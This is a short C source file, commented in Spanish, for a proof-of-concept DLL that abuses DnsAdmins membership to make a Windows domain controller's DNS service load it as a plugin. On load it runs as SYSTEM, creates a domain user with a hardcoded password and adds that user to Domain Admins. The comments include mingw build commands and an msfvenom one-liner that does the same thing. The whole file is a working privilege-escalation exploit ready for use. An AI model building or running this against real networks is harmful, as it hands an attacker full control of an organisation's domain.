/* dnsplugin.c  —  DLL para la PoC de DnsAdmins -> DomainAdmin.
 *
 * El servicio DNS del DC (dns.exe) corre como SYSTEM. Un miembro de DnsAdmins
 * puede hacer que cargue esta DLL (ServerLevelPluginDll). Al cargarla, el payload
 * se ejecuta como SYSTEM EN EL CONTROLADOR DE DOMINIO -> Domain Admin de facto.
 *
 * Compilar en Kali (o cualquier host con mingw):
 *   x86_64-w64-mingw32-gcc dnsplugin.c -shared -o dnsplugin.dll
 *
 * Alternativa con msfvenom (sin escribir C):
 *   msfvenom -p windows/x64/exec CMD='net group "Domain Admins" pwned /add /domain' -f dll -o dnsplugin.dll
 *
 * El payload corre en DLL_PROCESS_ATTACH (al cargar la DLL). El servicio DNS quizá
 * no termine de arrancar (esta DLL no es un plugin real), pero el payload YA se ejecuto.
 */
#include <windows.h>

void payload(void) {
    /* Como SYSTEM en el DC: creamos un usuario de dominio y lo metemos en Domain Admins. */
    system("net user pwned P@ssw0rd123! /add /domain");
    system("net group \"Domain Admins\"      pwned /add /domain");  /* AD en ingles  */
    system("net group \"Admins. del dominio\" pwned /add /domain"); /* AD en espanol */
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    switch (reason) {
        case DLL_PROCESS_ATTACH:
            payload();
            break;
    }
    return TRUE;
}
